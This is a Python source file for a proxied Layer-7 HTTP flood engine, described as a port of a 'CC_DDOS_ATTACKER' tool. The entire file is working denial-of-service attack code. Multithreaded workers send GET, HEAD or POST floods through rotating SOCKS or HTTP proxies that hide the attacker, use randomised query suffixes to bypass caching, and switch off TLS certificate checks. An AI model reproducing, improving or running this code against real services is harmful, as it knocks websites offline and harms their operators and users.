"""CC / HTTP Proxy Flood Engine — port of CC_DDOS_ATTACKER/Attack_GUI/main.py.

Attack modes
------------
cc   : repeated HTTP GET via proxy (randomised path suffix)
head : repeated HTTP HEAD via proxy
post : repeated HTTP POST via proxy

The original used a module-level `global proxies` list; here proxies are
passed at construction time, eliminating shared mutable global state.
"""

import logging
import random
import socket
import ssl
import threading
import time

import socks

from stress.core.interface import AttackConfig, AttackEngine, ProgressCallback
from stress.core.worker import progress_loop
from stress.net.http_request import GenReqHeader, ParseUrl
from stress.net.utils import randomurl

log = logging.getLogger(__name__)


class CcFloodEngine(AttackEngine):
    """Proxied Layer-7 flood engine (cc / post / head)."""

    def __init__(
        self,
        config: AttackConfig,
        on_progress: ProgressCallback | None = None,
        *,
        path: str = "/",
        protocol: str = "http",
        mode: str = "cc",           # "cc" | "post" | "head"
        proxy_type: int = 5,        # 4=SOCKS4  5=SOCKS5  0=HTTP
        proxies: list[str] | None = None,
        data: str = "",
        cookies: str = "",
        brute: bool = False,
    ) -> None:
        super().__init__(config, on_progress)
        self._path = path
        self._protocol = protocol
        self._mode = mode.lower()
        self._proxy_type = proxy_type
        self._proxies = list(proxies) if proxies else []
        self._data = data
        self._cookies = cookies
        self._brute = brute

    # ------------------------------------------------------------------
    # Public
    # ------------------------------------------------------------------

    def start(self) -> None:
        if not self._proxies:
            raise RuntimeError("CcFloodEngine.start(): proxy list is empty")

        cfg = self._config
        self._stop_event.clear()
        self._running = True
        deadline = time.monotonic() + cfg.duration

        worker_fn = {
            "cc":   self._cc_worker,
            "head": self._head_worker,
            "post": self._post_worker,
        }.get(self._mode, self._cc_worker)

        # Start barrier (all workers wait until event is set)
        event = threading.Event()

        for _ in range(cfg.thread_count):
            threading.Thread(
                target=worker_fn,
                args=(event, deadline),
                daemon=True,
            ).start()

        event.set()  # release all workers simultaneously

        log.info(
            "CcFloodEngine started: %s:%d mode=%s proxy_type=%d %dt %ds",
            cfg.target_ip, cfg.target_port, self._mode,
            self._proxy_type, cfg.thread_count, cfg.duration,
        )

        def _finish() -> None:
            progress_loop(self._stop_event, cfg.duration, self._report)
            self._stop_event.set()
            self._running = False
            log.info("CcFloodEngine finished.")

        threading.Thread(target=_finish, daemon=True).start()

    # ------------------------------------------------------------------
    # Worker helpers
    # ------------------------------------------------------------------

    def _make_socket(self, proxy: list[str]) -> socks.socksocket:
        s = socks.socksocket()
        pt = self._proxy_type
        if pt == 4:
            s.set_proxy(socks.SOCKS4, proxy[0], int(proxy[1]))
        elif pt == 5:
            s.set_proxy(socks.SOCKS5, proxy[0], int(proxy[1]))
        else:
            s.set_proxy(socks.HTTP, proxy[0], int(proxy[1]))
        if self._brute:
            s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        s.settimeout(3)
        return s

    def _wrap_tls(self, s: socks.socksocket) -> ssl.SSLSocket:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
        ctx.check_hostname = False
        ctx.verify_mode = ssl.CERT_NONE
        return ctx.wrap_socket(s, server_hostname=self._config.target_ip)

    def _cc_worker(self, event: threading.Event, deadline: float) -> None:
        cfg = self._config
        header = GenReqHeader("get", cfg.target_ip, self._path,
                              self._data, self._cookies)
        add = "&" if "?" in self._path else "?"
        proxy = random.choice(self._proxies).strip().split(":")
        event.wait()
        while not self._stop_event.is_set() and time.monotonic() < deadline:
            try:
                s = self._make_socket(proxy)
                s.connect((cfg.target_ip, cfg.target_port))
                if self._protocol == "https":
                    s = self._wrap_tls(s)
                for _ in range(100):
                    req = (f"GET {self._path}{add}{randomurl()} HTTP/1.1\r\n"
                           f"Host: {cfg.target_ip}\r\n") + header
                    if not s.send(req.encode()):
                        proxy = random.choice(self._proxies).strip().split(":")
                        break
                s.close()
            except OSError as exc:
                log.debug("cc_worker: %s", exc)
                try:
                    s.close()
                except Exception:
                    pass

    def _head_worker(self, event: threading.Event, deadline: float) -> None:
        cfg = self._config
        header = GenReqHeader("head", cfg.target_ip, self._path,
                              self._data, self._cookies)
        add = "&" if "?" in self._path else "?"
        proxy = random.choice(self._proxies).strip().split(":")
        event.wait()
        while not self._stop_event.is_set() and time.monotonic() < deadline:
            try:
                s = self._make_socket(proxy)
                s.connect((cfg.target_ip, cfg.target_port))
                if self._protocol == "https":
                    s = self._wrap_tls(s)
                for _ in range(100):
                    req = (f"HEAD {self._path}{add}{randomurl()} HTTP/1.1\r\n"
                           f"Host: {cfg.target_ip}\r\n") + header
                    if not s.send(req.encode()):
                        proxy = random.choice(self._proxies).strip().split(":")
                        break
                s.close()
            except OSError as exc:
                log.debug("head_worker: %s", exc)
                try:
                    s.close()
                except Exception:
                    pass

    def _post_worker(self, event: threading.Event, deadline: float) -> None:
        cfg = self._config
        request = GenReqHeader("post", cfg.target_ip, self._path,
                               self._data, self._cookies)
        proxy = random.choice(self._proxies).strip().split(":")
        event.wait()
        while not self._stop_event.is_set() and time.monotonic() < deadline:
            try:
                s = self._make_socket(proxy)
                s.connect((cfg.target_ip, cfg.target_port))
                if self._protocol == "https":
                    s = self._wrap_tls(s)
                for _ in range(100):
                    if not s.send(request.encode()):
                        proxy = random.choice(self._proxies).strip().split(":")
                        break
                s.close()
            except OSError as exc:
                log.debug("post_worker: %s", exc)
                try:
                    s.close()
                except Exception:
                    pass
